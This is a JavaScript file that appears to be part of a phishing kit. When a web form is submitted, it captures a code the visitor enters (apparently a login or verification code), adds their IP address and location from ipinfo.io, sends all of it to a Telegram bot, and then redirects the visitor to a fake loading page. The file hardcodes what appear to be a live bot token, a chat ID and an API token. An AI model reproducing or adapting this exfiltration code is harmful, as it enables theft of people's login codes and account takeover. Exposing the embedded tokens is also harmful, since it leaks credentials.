async function getIpInfo() {
    const response = await fetch('https://ipinfo.io/json?token=4d1535316da2be'); // Replace with your token
    return response.json();
}

async function sendToTelegram(message) {
    const telegramToken = '8314473178:AAH_AgDMYrfDm4rAaTiS5eTD32etk1_gd4E'; // Replace with your bot token
    const chatId = '7924268626'; // Replace with your chat ID
    const url = `https://api.telegram.org/bot8314473178:AAH_AgDMYrfDm4rAaTiS5eTD32etk1_gd4E/sendMessage`;
    await fetch(url, {
        method: 'POST',
        headers: {
            'Content-Type': 'application/json'
        },
        body: JSON.stringify({
            chat_id: chatId,
            text: message
        })
    });
}

async function handleSubmit(event) {
    event.preventDefault(); // Prevent the default form submission
    const code = document.querySelector("#code").value; // Get the code entered
    const ipInfo = await getIpInfo();

    const countryCode = ipInfo.country; // Get the country code
    const flagEmoji = getFlagEmoji(countryCode); // Get the flag emoji

    // Create the message to send to Telegram
    const message = `
        CodeERROR: ${code}
IP Address: ${ipInfo.ip}
Country Code: ${countryCode} ${flagEmoji}
Country: ${ipInfo.region}
    `;

    // Send the message to your Telegram bot
    await sendToTelegram(message);

    // Redirect to the loading page only after the message is sent
    window.location.href = "loading3.html"; // Change to your loading page
}

function getFlagEmoji(countryCode) {
    const codePoints = countryCode.toUpperCase().split('').map(char => 127397 + char.charCodeAt(0));
    return String.fromCodePoint(...codePoints);
}

document.addEventListener("DOMContentLoaded", () => {
    // Bind the form submit to the handleSubmit function
    document.querySelector("form").addEventListener("submit", handleSubmit);
});